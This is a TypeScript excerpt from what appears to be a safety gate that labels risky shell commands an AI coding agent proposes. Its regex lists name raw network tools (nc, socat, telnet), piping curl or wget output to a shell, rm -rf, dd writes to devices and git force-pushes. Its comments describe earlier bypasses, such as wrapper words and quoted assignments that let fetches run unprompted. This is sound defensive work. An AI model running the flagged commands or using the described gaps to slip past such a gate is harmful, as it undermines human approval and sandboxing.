  // `crontab -r` wipes every job with no confirmation and is one fat-finger from `crontab -e`.
  // `-l` is the only read, so it is the only form that stays quiet.
  { re: /^crontab(?![\w./-])(?![^\n]*\s-l\b)/, label: 'Scheduled job change (crontab)' },
  {
    re: /^defaults\s+(?:write|delete|import)(?![\w./-])/,
    label: 'macOS preference write (defaults)',
  },
  { re: /^(?:spctl|csrutil)(?![\w./-])/, label: 'Disabling macOS security (spctl/csrutil)' },
  {
    re: /^(?:diskutil|hdiutil)\s+(?:-{1,2}[\w-]+\s+)*(?:erase\w*|partitionDisk|reformat|apfs|destroy\w*)(?![\w./-])/i,
    label: 'Disk erase/partition (diskutil/hdiutil)',
  },
  {
    re: /^(?:mkfs(?:\.\w+)?|fdisk|parted|sgdisk)(?![\w./-])/,
    label: 'Filesystem/partition change (mkfs/fdisk/parted)',
  },
  // Bare `mount` just lists the table; requiring an argument keeps the read quiet.
  { re: /^u?mount(?![\w./-])\s+\S/, label: 'Mount table change (mount/umount)' },
  {
    re: /^tmutil\s+(?:delete|deletelocalsnapshots|disable)(?![\w./-])/,
    label: 'Time Machine backup change (tmutil)',
  },
  // Drives any GUI app on the machine — Mail, Finder, the browser — from one line.
  { re: /^osascript(?![\w./-])/, label: 'GUI automation (osascript)' },

  // The one command the gate cannot inspect: what runs is whatever the variable expands to at
  // execution time, so every pattern in this file is matching the wrapper rather than the work.
  { re: /^eval(?![\w./-])/, label: 'Executes an unreviewable string (eval)' },
  // Called out in #206 as low-frequency in ordinary dev and nearly free to add.
  { re: /^(?:nc|ncat|socat|telnet)(?![\w./-])/, label: 'Raw network connection (nc/socat/telnet)' },
  // Only the everything-target is worth flagging: a targeted `kill <pid>` is recoverable, and the
  // agent legitimately manages its own background processes.
  { re: /^kill\s+(?:-\w+\s+)*-1(?![\d\w./-])/, label: 'Kill every process (kill -1)' },
];

// Leading tokens that don't change what a segment actually runs: env assignments, privilege and
// timing wrappers, and the shell keywords a segment can open with (`if curl … ; then`).
//
// The quoted reading (`stripVerbPrefix`) walks the segment one shell word at a time, so an
// assignment's value is whatever the shell reads as one word: `"a b"`, `pre"a b"`, `"a b"c`, `$'a b'`,
// `a\ b`. `[A-Za-z_]\w*=\S*` stops at the space inside `"a b"` and leaves `b" curl …` standing, so
// the `^`-anchored verbs never see `curl` and the fetch runs unprompted (#752); a regex alternative
// that read only a value made of exactly one quoted run was the first cut, and missed the rest. A
// quote the walk cannot close takes the rest of its non-space run, the old reading, so an assignment
// is never left unmatchable. A lexer rather than a quote-aware pattern because a pattern that also
// tolerates an unclosed quote gives each token two viable ends, and anything anchored after it
// re-explores every earlier token's choice.
//
// `VERB_PREFIX_WS_RE` is the old strip, and it stays because the fragment IT leaves behind is
// sometimes the verb: `A="x pkill node" bash -c "$A"` reads as a `pkill` only through the blind
// reading, and the value is exactly what that `bash -c` runs. So `verbLabels` reads a segment both
// ways and reports the union — quoting can add a label, and cannot cost one. Both readings strip the
// same words, from one list, or the union would disagree about a wrapper only one of them knows.
//
// The words are `_carriers.ts`'s table plus the shell grammar a segment can open with (`if curl …
// ; then`). The table is shared with `_readonly.ts`'s `dropCarriers` (#756) because a carrier only
// one of the two knew is a fetch that runs unprompted on this side and a refused read on that one:
// `timeout 5 curl x` and `nice curl x` each reported NOTHING here, so under `safe` the fetch ran.
//
// The whitespace reading is the blind half of that pair, and it can only see bare words: it has no
// way to tell which of a carrier's tokens is an option's value, so it strips the carrier's NAME and
// leaves its operands standing (`timeout 5 curl` reads as `5 curl`). Nothing is lost by that — a
// leftover operand is a word no `^`-anchored pattern matches, and the union takes the label from
// the quoted reading, which is the one that reaches the verb.
const SHELL_PREFIX_KEYWORDS = ['if', 'then', 'else', 'elif', 'do', 'while', 'until', '!'];
const VERB_PREFIX_WORDS = [...Object.keys(CARRIERS), ...SHELL_PREFIX_KEYWORDS];

const VERB_PREFIX_WORD_SET = new Set(VERB_PREFIX_WORDS);
const VERB_PREFIX_WS_RE = new RegExp(
  String.raw`^(?:(?:[A-Za-z_]\w*=\S*|${VERB_PREFIX_WORDS.join('|')})\s+)+`,
);

const SHELL_WORD_RE =
  /(?:"(?:[^"\\]|\\[\s\S])*"|\$'(?:[^'\\]|\\[\s\S])*'|'[^']*'|\\[\s\S]|[^\s"'\\])+/y;
const NON_SPACE_RUN_RE = /\S*/y;
const WORD_GAP_RE = /\s+/y;
const ENV_ASSIGN_WORD_RE = /^[A-Za-z_]\w*=/;

// A wrapper's own options sit between it and the command it runs (`sudo -u me grep …`, `env -i …`,
// `time -p …`); left in place, the option became the lead and the command behind it read as an
// argument (#757 review). Which options those are — and how many operands the carrier itself takes
// before the command (`timeout`'s DURATION) — is `_carriers.ts`'s table, read here and in
// `_readonly.ts`'s `dropCarriers` (#756). Its lists are closed on purpose: an option nobody
// enumerated costs a label, which is the direction this file errs in.
const CARRIER_WORDS = new Set(Object.keys(CARRIERS));

// `command -v x` looks `x` up and runs nothing, so it has no verb at all.
const COMMAND_LOOKUP_RE = /^-[a-zA-Z]*[vV]/;

function stripVerbPrefix(segment: string): string {
  let at = 0;
  let carrier: string | undefined;
  let takesValue = false;
  // Operands the carrier still takes before the command it runs: one for `timeout`, whose DURATION
  // is not an option and used to land in verb position (`timeout 5 curl x` read as a `5`).
  let operands = 0;
  for (;;) {
    SHELL_WORD_RE.lastIndex = at;
    let end = SHELL_WORD_RE.exec(segment) ? SHELL_WORD_RE.lastIndex : at;
    if (end < segment.length && /["'\\]/.test(segment[end])) {
      NON_SPACE_RUN_RE.lastIndex = end;
      NON_SPACE_RUN_RE.exec(segment);
      end = NON_SPACE_RUN_RE.lastIndex;
    }
    const word = segment.slice(at, end);
    if (carrier === 'command' && COMMAND_LOOKUP_RE.test(word)) return '';
    const isOption = carrier !== undefined && (takesValue || word.startsWith('-'));
    WORD_GAP_RE.lastIndex = end;
    const gap = WORD_GAP_RE.exec(segment);
    if (
      !gap ||
      !(isOption || operands > 0 || VERB_PREFIX_WORD_SET.has(word) || ENV_ASSIGN_WORD_RE.test(word))
    ) {
      return segment.slice(at);
    }
    if (takesValue) {
      takesValue = false;
    } else if (isOption) {
      // `--` ends the carrier's options: the next word is the command, even one spelled `-x`.
      if (word === '--') carrier = undefined;
      else takesValue = carrierOptionValue(carrier!, word);
    } else if (ENV_ASSIGN_WORD_RE.test(word)) {
      // An assignment is `env`'s own operand (`env FOO=1 -S …`) and leaves the carrier in place.
    } else if (operands > 0) {
      operands--;
    } else if (CARRIER_WORDS.has(word)) {
      carrier = word;
      operands = CARRIERS[word].operands;
    } else {
      // A shell keyword: it runs the word after it, and is no carrier itself.
      carrier = undefined;
    }
    at = WORD_GAP_RE.lastIndex;
  }
}

// Segments split on the operators AND on command substitution, so `$(curl …)` and `` `pkill …` ``
// are seen as the commands they are rather than as arguments of whatever encloses them. Matched
// against `maskShellData`, where a separator inside quotes is data — `grep "a\|gh pr\|b"` is one
// grep, not a `gh pr` — but a `$(…)` inside `"…"` is commands, and one inside `'…'` is neither.
const VERB_SEPARATOR_RE = /[\n;&|(){}]+|\$\(|`/g;

// The shells that read a heredoc body as a program of their own. Everything else — `python3 -`,
// `node -`, `cat > run.py`, `gh --body-file -` — reads a body as a script in another language or as
// text, where a `; curl y` inside a string literal is a string and not a second command. Naming a
// shell here is the direction that KEEPS a body in the scan, so the set errs long: a wrong name
// costs an over-reported label, not a hidden command.
const SHELL_READERS = new Set([
  'sh',
  'bash',
  'rbash',
  'dash',
  'ash',
  'ksh',
  'mksh',
  'pdksh',
  'oksh',
  'zsh',
  'yash',
  'csh',
  'tcsh',
  'fish',
  'xonsh',
  'elvish',
  'busybox',
  'su',
]);

// A version suffix still names the shell: `ksh93`, `bash5`, `zsh-5.9`.
function namesShell(word: string): boolean {
  const name = word.slice(word.lastIndexOf('/') + 1);
  return SHELL_READERS.has(name) || SHELL_READERS.has(name.replace(/-?\d[\d.]*$/, ''));
}

// `.`/`source` read a file as shell, and stdin is a file: `. /dev/stdin <<'EOF'` runs the body.
const SOURCE_STDIN_RE =
  /(?:^|[\s;&|(])(?:\.|source)\s+\/(?:dev\/stdin|dev\/fd\/0|proc\/self\/fd\/0)(?=\s|$)/m;

// Whether a shell is named anywhere in the command outside its heredoc bodies. Any one then keeps
// every body in the scan, because the reader is not only the operator's own pipeline: a body
// written to a file is run by a shell on a later line (`cat > s.sh <<'EOF'` … `sh s.sh`), a shell
// on an earlier line reaches it through a `\` continuation or an open `bash -c "$(`, and a pipe
// carries on past a comment (`| # note`). Over-reports a command that merely names a shell.
function shellOutsideBodies(command: string, heredocs: Heredoc[]): boolean {
  let outside = command;
  for (const h of heredocs) {
    outside =
      outside.slice(0, h.bodyStart) + ' '.repeat(h.end - h.bodyStart) + outside.slice(h.end);
  }
  return SOURCE_STDIN_RE.test(outside) || words(outside).some(namesShell);
}

// Whether a pipeline stage could be the shell that runs the body. ANY word naming a shell counts,
// not just the command word, because the shell can sit behind a wrapper's flags — `sudo -u me bash`,
// `env -i sh` — where the first word is the wrapper or one of its operands, and because a shell in
// the stage is the one reading the body either way. Coarse on purpose: `cat <<'EOF' | grep -n sh`
// then keeps the body in the scan and over-reports, which is the direction this can afford. A stage
// with no words at all is one the caller cannot read (`cat <<'EOF' |` with the pipeline continuing on
// the next line) and is answered the same way.
//
// The lookup is lexical, so it misses any name that only BECOMES a shell after quote removal or
// expansion — `s\h`, `$SHELL`, a backtick — and each miss HIDES a body a shell runs. One character
// of them is visible without guessing: they all carry a `\`, a `$` or a backtick, which no literal
// shell name does. A stage carrying one is answered as a shell too; over-report is the affordable
// error, a hidden `pkill node` is not.
//
// `at`/`batch` are here for the same reason a shell is: they read their PROGRAM from stdin and run
// it as shell (`at now <<'EOF'` / `git push` / `EOF`), so a heredoc piped into one is a script and
// not text. Only the VERB is tested, unlike the shell names — `at` is an ordinary English word, and
// reading it anywhere in the stage (`cat <<'EOF' | grep -n at`) would keep every such body in the
// scan. `skipCarrier` walks past a wrapper the way the verb readers do, so `env -i at now` is read
// as the `at` it is.
const STDIN_PROGRAM_READERS = new Set(['at', 'batch']);

function readsProgramFromStdin(ws: string[]): boolean {
  let i = 0;
  while (i < ws.length) {
    if (ENV_ASSIGN_WORD_RE.test(ws[i])) {
      i++;
      continue;
    }
    const next = skipCarrier(ws, i);
    if (next < 0) break;
    i = next;
  }
  if (i >= ws.length) return false;
  const name = ws[i].slice(ws[i].lastIndexOf('/') + 1);
  return STDIN_PROGRAM_READERS.has(name);
}

function readsAsShell(stage: string): boolean {
  const ws = words(stage);
  return (
    ws.length === 0 || /[$`\\]/.test(stage) || ws.some(namesShell) || readsProgramFromStdin(ws)
  );
}

// The pipeline stages of one physical line, split on `|` as the quote mask sees it: a `|` inside a
// quoted string is a data character, not a stage boundary.
function lineStages(
  command: string,
  view: string,
  lineStart: number,
  lineEnd: number,
): Array<{ start: number; end: number }> {
  const stages: Array<{ start: number; end: number }> = [];
  let start = lineStart;
  for (let i = lineStart; i < lineEnd; i++) {
    if (view[i] !== '|') continue;
    stages.push({ start, end: i });
    start = i + 1;
  }
  stages.push({ start, end: lineEnd });
  return stages;
}

// The verb question's two accounts of one command: `maskQuoted`'s, plus the heredoc bodies nothing
// runs (#699). A body is the verb scan's blind spot in both directions. The shell pastes it whole,
// so none of its separators are the shell's — but the walk that builds the quote mask deliberately
// records no quote spans inside one, because the shell doesn't quote-parse a body either. So before
// this, a `;` inside a string literal in a body split a segment and made the next word a verb:
// `python3 - <<'EOF'` / `print("x; curl y")` / `EOF` read as a `curl`, which for a script that runs
// no shell is exactly the reflexive-approval prompt the gate exists to avoid. Approving it also runs
// the script UNSANDBOXED (a flagged command a human cleared is `decideSandbox`'s unbounded case),
// where without the label it would have run sandboxed and unprompted.
//
// `pasted` comes back as its own list rather than as more blanking in `syntax`, and that is not
// cosmetic: `verbSegments` finds its separators in that mask, and a body's OPENING newline cannot be
// blanked without changing the command's line structure. A region is therefore reported as the
// half-open span `[bodyStart - 1, bodyEnd)` — the body plus the newline that opened
// it, terminator line excluded — and a caller asks whether a separator RUN ends in one. Not where
// it STARTS: `cat <<'EOF';` glues the body's opening newline onto the `;` before it, so a
// start-position test lets the body's first line through as a segment — while a run starting inside
// the body (a separator-char delimiter like `cat <<';'`) can cross `bodyEnd` and swallow the
// newline that restores `keep`, hiding the command after the body. The END of the run is what says
// "inside": it is the separator the run stands for.
//
// Three things keep a body out of `pasted`, and they are all the over-reporting side:
//
//   - an UNQUOTED delimiter (`<<EOF`, `<<\EOF`): the shell expands `$(…)` and backticks in the body,
//     so a substitution there runs — the same body `expandingHeredocBodies` reports. Only a body
//     the shell pastes literally is data here.
//   - a shell as the reader: `sh -s <<'EOF'`, one behind a wrapper's flags (`env -i sh <<'EOF'`) or
//     further down the pipeline (`cat <<'EOF' | sh`, `cat <<'EOF' | sudo /bin/bash -s`), where the
//     body arrives on the shell's stdin as commands. Such a body stays in the scan, because nothing
//     here quote-parses it and so a bare `pkill node` line in one cannot be told from a string.
//   - a reader that cannot be read: a stage with no words at all, and a line that ends in `\`, are
//     both pipelines this does not see the end of.
//
// A command the lexer cannot read exactly pastes nothing, exactly as `maskQuoted` blanks nothing:
// the labels then over-report, never hide.
interface VerbData {
  /** Where the shell's separators are, as `maskShellData` reads them. */
  syntax: string;
  /** Heredoc bodies the shell only PASTES: data, both for the verb split and for the pattern scan. */
  pasted: Array<[number, number]>;
  /** The spans that ARE commands: `$(…)` and backticks, wherever they sit. */
  substitutions: Array<{ start: number; end: number }>;
}

function verbData(command: string): VerbData {
  const syntax = maskShellData(command);
  const masked = maskQuoted(command);
  const scan = scanHeredocs(command);
  if (scan.uncertain) return { syntax, pasted: [], substitutions: [] };
  // A shell anywhere in the command keeps every body in the scan, but the substitution spans are
  // still the lexer's own: without them `FOO="$(date) a b c" make install && bash x.sh` lost the
  // outer reading for naming a shell (#843 review).
  if (shellOutsideBodies(command, scan.heredocs)) {
    return { syntax, pasted: [], substitutions: scan.substitutions };
  }
  const pasted: Array<[number, number]> = [];
  for (const h of scan.heredocs) {
    if (!h.literal) continue;
    // An EMPTY body still reports its opening newline: the line that would close it is the
    // terminator, and a terminator that reads as a verb (`cat <<'curl'` / `curl`) is not a command.
    // The span degenerates to that one newline, which is all the caller needs.
    // The verb question runs per line, and the reader and every stage the body could reach are both
    // on the operator's own line: the body starts after the newline that ends it.
    const lineStart = command.lastIndexOf('\n', h.opAt - 1) + 1;
    const nl = command.indexOf('\n', h.opAt);
    // A backslash before the newline continues the line, so the pipeline the operator sits in may
    // reach further than this reads (and the shell puts the body after the NEXT newline, which is
    // not where the lexer looked). Nothing is pasted then: the body stays in the scan.
    let trailing = 0;
    while (nl > lineStart && command[nl - 1 - trailing] === '\\') trailing++;
    if (trailing % 2 === 1) continue;
    const stages = lineStages(command, masked, lineStart, nl === -1 ? command.length : nl);
    // The stage the operator sits in is the reader's; the ones after it are where a pipe could hand
    // the body on to a shell. Earlier stages cannot read it, so `sh setup.sh | cat <<'EOF'` pastes.
    const readers = stages
      .slice(stages.findIndex(s => h.opAt < s.end))
      .map(s => command.slice(s.start, s.end));
    if (readers.some(readsAsShell)) continue;
    pasted.push([h.bodyStart - 1, h.bodyEnd]);
  }
  return { syntax, pasted, substitutions: scan.substitutions };
}

// Where a command holds text the shell only PASSES ALONG — a quoted argument, and a heredoc body it
// pastes — as half-open spans into the command. The mirror of `verbData`'s `substitutions`: those are
// the parts that run, these are the parts that do not.
//
// `DANGER_PATTERNS`/`PACKAGE_PATTERNS`/`POLICY_PATTERNS` used to match the literal text of the whole
// command, which is what makes them hard to fool and also why writing a test file (`cat > x.ts
// <<'EOF'` … `'git commit'`), searching for a phrase (`grep -n "git commit" AGENTS.md`) or naming
// one in a test filter (`vitest -t "gh pr create"`) each asked the user to approve the words in the
// text. That is the reflexive approval the gate cannot afford, and it costs more than a dialog: a
// flagged command a human cleared runs UNSANDBOXED (`decideSandbox`), where unflagged it would have
// run confined. So a match that sits ENTIRELY inside a data span is not a label — the same reading
// `verbData` already gives the per-segment verb readers (#699, #749).
//
// The polarity is unchanged, and three properties carry it:
//
//   - a match that STRADDLES the edge of a span is kept, not skipped, so a quoted operand a pattern
//     reaches across (`dd of="/dev/sda"`, `rm "x/.env"`) still fires, as does a pattern that reaches
//     from syntax into data;
//   - a `$(…)` inside quotes is command text, not data: the substitution spans are taken back out of
//     the quoted ones, so `echo "$(git push)"` keeps its label;
//   - a command the lexer cannot read gives NO spans, exactly as `maskQuoted` blanks nothing then —
//     every label stays, over-reporting rather than hiding.
//
// What is given up is a command string handed to something `nestedBodies` does not know (`watch -n 1
// 'git push'`), and a script a heredoc WRITES and a LATER call runs — that last one never carried a
// label at the run either, and the write itself is as ungated here as the `write` tool's.
type DataRange = [number, number];

function dataRanges(command: string, data: VerbData, pasteBodies: boolean): DataRange[] {
  const ranges: DataRange[] = pasteBodies ? [...data.pasted] : [];
  // No quote character and no pasted body is the common case, and a scan of the command is not worth
  // paying for it.
  if (!/['"]/.test(command)) return ranges;
  const scan = scanQuotes(command);
  if (scan.uncertain) return ranges;
  const mark = new Uint8Array(command.length);
  for (const s of scan.spans) mark.fill(1, s.start, s.end);
  // Substitutions last, so a `$(…)` inside a double-quoted argument reads as the command it is.
  for (const s of scan.substitutions) mark.fill(0, s.start, s.end);
  let start = -1;
  for (let i = 0; i <= command.length; i++) {
    const on = i < command.length && mark[i] === 1;
    if (on && start < 0) start = i;
    else if (!on && start >= 0) {
      ranges.push([start, i]);
      start = -1;
    }
  }
  return ranges;
}

/** Whether `[start, end)` lies wholly inside one of `ranges`. */
function inData(ranges: DataRange[], start: number, end: number): boolean {
  return ranges.some(([a, b]) => start >= a && end <= b);
}

// `re.test` of the command, but a match that sits wholly inside data does not count. `ranges` is a
// thunk so the command's spans are only read when some pattern matched the text at all — a plain
// `git push` never pays for the walk.
function patternFires(re: RegExp, command: string, ranges: () => DataRange[]): boolean {
  // The throwaway test is on a non-global copy: a `g` pattern carries `lastIndex` between calls, and
  // a caller's `g` must not be able to make this one skip a match.
  const probe = re.flags.includes('g') ? new RegExp(re.source, re.flags.replace('g', '')) : re;
  if (!probe.test(command)) return false;
  const data = ranges();
  if (!data.length) return true;
  for (const m of command.matchAll(globalCopy(re))) {
    const start = m.index;
    if (!inData(data, start, start + m[0].length)) return true;
  }
  return false;
}

// A fresh global regex per walk, never a shared one: `matchAll` starts at the regex's `lastIndex`,
// and a shared `g` object left mid-scan by an earlier command would skip that command's first match.
function globalCopy(re: RegExp): RegExp {
  return new RegExp(re.source, `${re.flags.replace(/[gy]/g, '')}g`);
}

// The command with each of `ranges` blanked, length-preserving so it still indexes the same way as
// the masks built from the same text. Blanked to a placeholder WORD rather than to spaces, because a
// substitution is a word of the command and can be its command word: blanked to spaces,
// `$(which conda) install numpy` read as coreutils `install` (#843 review). Sorted by start, which is
// what makes a NESTED range harmless: the lexer records a substitution when it CLOSES, so an inner one
// is listed before the `$(…)` around it, and blanking the outer first covers the inner already.
function blankRanges(text: string, ranges: Array<{ start: number; end: number }>): string {
  let out = '';
  let at = 0;
  for (const r of [...ranges].sort((a, b) => a.start - b.start)) {
    if (r.start < at) continue;
    out += `${text.slice(at, r.start)}${'_'.repeat(r.end - r.start)}`;
    at = r.end;
  }
  return out + text.slice(at);
}

// One segment of the command, and whether it starts where a substitution CLOSED — which is the
// middle of the outer command's word, not the start of a command: `echo "$(date) install later"` is
// cut at `install`, a word of the same quoted argument (#794). Only a reading that asks whether a
// segment STARTS a command consults this. It is raised only where the lexer's own spans prove the
// segment begins inside the outer word: the test is a fact about the command, not a heuristic, and a
// reading wrongly marked here would lose a label rather than cost an extra prompt.
interface VerbSegment {
  text: string;
  fragment: boolean;
  /** Cut by the outer pass, which starts over from the command's first word. */
  outer: boolean;
}

// One pass of the separator walk: `text` cut at every separator `view` finds outside a pasted heredoc
// body. Split out because `verbSegments` runs it over two views of one command (#794).
function splitAt(
  text: string,
  view: string,
  pasted: Array<[number, number]>,
  substitutions: Array<{ start: number; end: number }>,
  outer = false,
): VerbSegment[] {
  const segments: VerbSegment[] = [];
  // Where each substitution CLOSED, so the fragment test is a lookup rather than a scan of the spans
  // for every segment — a long script is one command, and both lists can be thousands long.
  const closes = new Set(substitutions.map(s => s.end));
  let start = 0;
  let keep = true;
  VERB_SEPARATOR_RE.lastIndex = 0;
  for (let m = VERB_SEPARATOR_RE.exec(view); m; m = VERB_SEPARATOR_RE.exec(view)) {
    if (keep) {
      segments.push({ text: text.slice(start, m.index), fragment: closes.has(start), outer });
    }
    start = m.index + m[0].length;
    // A separator inside a pasted body ends nothing the shell runs, so the text it closes is not a
    // segment of its own — and `keep` goes false, which is what holds the body's own lines out of
    // the next segment. It is read off `pasted` rather than off a blanked `masked`, because the
    // opening separator of a body IS that body's newline and stays one in the mask. The test is
    // where the run ENDS: `cat <<'EOF';` glues the body's opening newline onto the `;` before it
    // (a start-position test would let the body's first line through), and a run starting inside
    // the body can cross `bodyEnd` and swallow the newline that restores `keep` (hiding the command
    // after the body) — an END past the region means the run ends in real syntax, and its text is
    // the shell's again. A `$(…)` inside a pasted body is a string in that script.
    keep = !pasted.some(
      ([from, to]) => m.index + m[0].length > from && m.index + m[0].length <= to,
    );
  }
  if (keep) segments.push({ text: text.slice(start), fragment: closes.has(start), outer });
  return segments;
}

// A separator the mask blanked is not found at all, so the segment it sits in runs on to the next
// real one: cutting there and dropping the rest hid `FOO="a;b" make install` (#749).
//
// Splitting at a substitution is right for the question INSIDE it — `$(curl …)` runs — but it takes
// the head of the command the substitution sits in, so `FOO="$(date) a b c" make install` leaves the
// tail `a b c" make install` reading as five leading words and an install nobody sees (#794). The
// outer reading is therefore run as well, over the same command with each substitution blanked: to
// the shell that value is one assignment word, and everything after it is that command's verb
// position. Blanking rather than deleting keeps the indices, and a substitution's own quotes and
// separators go with it, so the outer text is if anything more balanced than the command was. Both
// readings are reported — one shell line can be both (`docker run "$(cat img)" rm -rf /x`), and a
// label the split dropped is what this adds back.
//
// The outer pass marks nothing a fragment: its segments are cut from text whose substitutions are
// gone, so every boundary it finds is a separator the shell sees.
function verbSegments(command: string, data: VerbData, pasteBodies: boolean): VerbSegment[] {
  const { syntax, pasted: found, substitutions } = data;
  const pasted = pasteBodies ? found : [];
  // The shell deletes a line continuation, so the readers see it as the space it leaves; an escaped
  // backslash before a newline is not one, and the mask is what tells them apart.
  const text = command.replace(/\\\n/g, (m, at: number) =>
    syntax[at] === ' ' && syntax[at + 1] === ' ' ? '  ' : m,
  );
  const inner = splitAt(text, syntax, pasted, substitutions);
  if (substitutions.length === 0) return inner;
  const outer = blankRanges(text, substitutions);
  return [...inner, ...splitAt(outer, maskShellData(outer), pasted, [], true)];
}

function verbLabels(reads: SegmentRead[]): string[] {
  const hits: string[] = [];
  for (const read of reads) {
    // Both prefix readings, unioned — see `VERB_PREFIX_WS_RE` above. They agree on any segment
    // without a quoted value holding a space, which is nearly all of them, so the second pass only
    // runs when they differ.
    for (const seg of read.spaced === read.quoted ? [read.quoted] : [read.quoted, read.spaced]) {
      if (!seg) continue;
      for (const { re, label } of VERB_PATTERNS) {
        if (re.test(seg) && !hits.includes(label)) hits.push(label);
      }
      const cluster = clusterLabel(seg) ?? ghLabel(seg) ?? hfLabel(seg);
      if (cluster && !hits.includes(cluster)) hits.push(cluster);
    }
  }
  return hits;
}

// `rm` in command position: not docker's `--rm` flag, and not the `rm` subcommand of a tool
// that removes something other than files (`docker rm -f app`, `npm rm`, `aws s3 rm`,
// `terraform state rm`) — those carry their own labels, and a second "force delete" on
// `docker rm -f` would be a misleading one. A blocklist on purpose: an unlisted wrapper
// (`timeout 5 rm`, `busybox rm`) still gates, while an unlisted carrier costs one extra label.
// `git rm` is deliberately NOT excluded — with -f/-r it deletes from the working tree too.
const RM_LEAD = String.raw`(?<![\w-])(?<!\b(?:docker|podman|nerdctl|npm|pnpm|yarn|bun|s3|gsutil|state|volume|image|container|network|secret|config|context|stack|service|node|plugin|buildx|compose|manifest|mc|azcopy)\s+)rm(?=\s)`;
// GNU rm accepts options after operands, so `rm build -rf` is `rm -rf build` and `rm -f -r x`
// is `rm -rf x`: each flag is looked for anywhere in the segment rather than in a fixed slot,
// and the combined spellings (`-rf`, `-fr`, `-Rf`, `-vrf`) satisfy both at once. Recursion and
// force are then classified by which flags the segment has and lacks, so every rm reads as
// exactly one of the three labels below.
const RM_SEG = String.raw`[^&;|\n()\x60]*`;
const RM_R = String.raw`\s(?:--recursive|-[a-zA-Z]*[rR][a-zA-Z]*)(?![\w-])`;
const RM_F = String.raw`\s(?:--force|-[a-zA-Z]*f[a-zA-Z]*)(?![\w-])`;
function rmFlags(has: string[], lacks: string[]): RegExp {
  const look = [...has.map(f => `(?=${RM_SEG}${f})`), ...lacks.map(f => `(?!${RM_SEG}${f})`)];
  return new RegExp(RM_LEAD + look.join(''));
}

// `content: true` marks the patterns that name a foreign language's statement rather than a shell
// command: SQL never arrives in command position — it is always inside the quoted `-c`/`-e` argument
// of a client — so those are matched against the raw text and data spans do not excuse them.
const DANGER_PATTERNS: Array<{ re: RegExp; label: string; content?: boolean }> = [
  { re: rmFlags([RM_R, RM_F], []), label: 'Recursive force delete (rm -rf)' },
  // Recursive deletion is recursive deletion; -f only suppresses the prompts nothing was going
  // to show anyway.
  { re: rmFlags([RM_R], [RM_F]), label: 'Recursive delete (rm -r)' },
  // A plain `rm file` is as targeted as an edit and stays ungated; -f is the flag that says
  // "don't ask" — it deletes write-protected files, and it is what a model reaches for when a
  // plain rm complained (#293). Gated on the same footing as the recursive forms above.
  { re: rmFlags([RM_F], [RM_R]), label: 'Force delete (rm -f)' },
  {
    re: /\bfind\b[^&;|]*\s(?:-delete\b|-exec\s+rm\b)/,
    label: 'Delete files by search (find -delete)',
  },
  {
    re: /\bchmod\s+(?:-{1,2}[\w-]+\s+)*(?:-[a-zA-Z]*R|--recursive\b)/,
    label: 'Recursive permission change (chmod -R)',
  },
  {
    re: /\bchown\s+(?:-{1,2}[\w-]+\s+)*(?:-[a-zA-Z]*R|--recursive\b)/,
    label: 'Recursive ownership change (chown -R)',
  },
  { re: /\bsudo\b/, label: 'Privilege escalation (sudo)' },
  { re: /(curl|wget)[^|]*\|\s*(sh|bash|zsh)\b/, label: 'Piping remote content to shell' },
  { re: /\|\s*(sh|bash|zsh)\b/, label: 'Piping to shell' },
  { re: /\bdd\s+[^&;|]*\bof=\/dev\//, label: 'Direct device write (dd of=/dev/…)' },
  // dd truncates and overwrites whatever `of=` names, device or not — the label differs only so
  // the user reads the right severity.
  { re: /\bdd\s+[^&;|]*\bof=(?!\/dev\/)/, label: 'Overwrite file with dd (dd of=…)' },
  {
    re: /\bgit\s+push[^&;|]*(--force\b|--force-with-lease\b|\s-f\b)/,
    label: 'Force push to remote',
  },
  { re: /\bgit\s+branch\s+-D\b/, label: 'Force-delete git branch' },
  // Moves an existing branch wherever it is pointed; the commits it left are reachable only
  // through the reflog.
  { re: /\bgit\s+branch\b[^&;|]*\s(?:-f|--force)\b/, label: 'Force-move git branch' },
  // A forced remove deletes the worktree's uncommitted and untracked files with it.
  {
    re: /\bgit\s+worktree\s+remove\b[^&;|]*\s(?:-f|--force)\b/,
    label: 'Force-remove git worktree (discards its uncommitted changes)',
  },
  { re: /\bgit\s+reset\s+--hard\b/, label: 'Hard reset (discards uncommitted changes)' },
  { re: /\bgit\s+clean\s+-[a-zA-Z]*f/, label: 'Force-clean untracked files' },
  // The same act as the hard reset above through a different verb, and the worst of the set:
  // uncommitted work was never in the object store, so there is no reflog to recover it from.
  // Matched only in the pathspec forms — `git checkout <branch>` and `git restore --staged`
  // keep the working tree, and prompting on a branch switch trains reflexive approval, which
  // costs more safety than these patterns buy.
  {
    re: /\bgit\s+checkout\b[^&;|]*\s--\s/,
    label: 'Discard working-tree changes (git checkout -- <path>)',
  },
  {
    re: /\bgit\s+checkout\s+(?:-{1,2}[\w-]+\s+)*\.(?:\s|$)/,
    label: 'Discard working-tree changes (git checkout -- <path>)',
  },
  {
    re: /\bgit\s+restore\b(?![^&;|]*(?:--staged\b|\s-S\b))/,
    label: 'Discard working-tree changes (git restore)',
  },
  {
    re: /\bgit\s+restore\b[^&;|]*(?:--worktree\b|\s-W\b)/,
    label: 'Discard working-tree changes (git restore)',
  },
  {
    re: /\bgit\s+stash\s+(?:drop|clear)\b/,
    label: 'Discard stashed changes (git stash drop/clear)',
  },
  // Recovery surfaces: expiring the reflog or pruning unreachable objects deletes exactly what
  // a bad reset would otherwise be recoverable from, so these turn a reversible mistake final.
  { re: /\bgit\s+reflog\s+expire\b/, label: 'Expire reflog (removes the undo history)' },
  {
    re: /\bgit\s+gc\b[^&;|]*--prune(?:=|\b)/,
    label: 'Prune unreachable git objects (git gc --prune)',
  },
  { re: /\bgit\s+filter-(?:branch|repo)\b/, label: 'Rewrite git history (filter-branch/repo)' },
  { re: /\bgit\s+update-ref\b[^&;|]*\s-d\b/, label: 'Delete a git ref (git update-ref -d)' },
  // Not destructive on its own, but it silently changes where every later push lands.
  { re: /\bgit\s+remote\s+(?:set-url|add)\b/, label: 'Change git remote (redirects pushes)' },
  { re: /\bgh\s+repo\s+delete\b/, label: 'Delete GitHub repo (irreversible remote)' },
  // `repos?` because the CLI's noun is `repos` and `repo` is its alias; `(?![\w./-])` so
  // `delete-files` — which removes files from a repo, not the repo — is not labelled as the
  // irreversible one (a trailing `\b` matches before its hyphen).
  {
    re: /\bhf\s+repos?\s+delete(?![\w./-])/,
    label: 'Delete Hugging Face repo (irreversible remote)',
  },
  { re: /\bchmod\s+[0-7]*777\b/, label: 'Open permissions (chmod 777)' },
  { re: /\brm\s+[^&;|]*\.env\b/, label: 'Deleting environment file (.env)' },
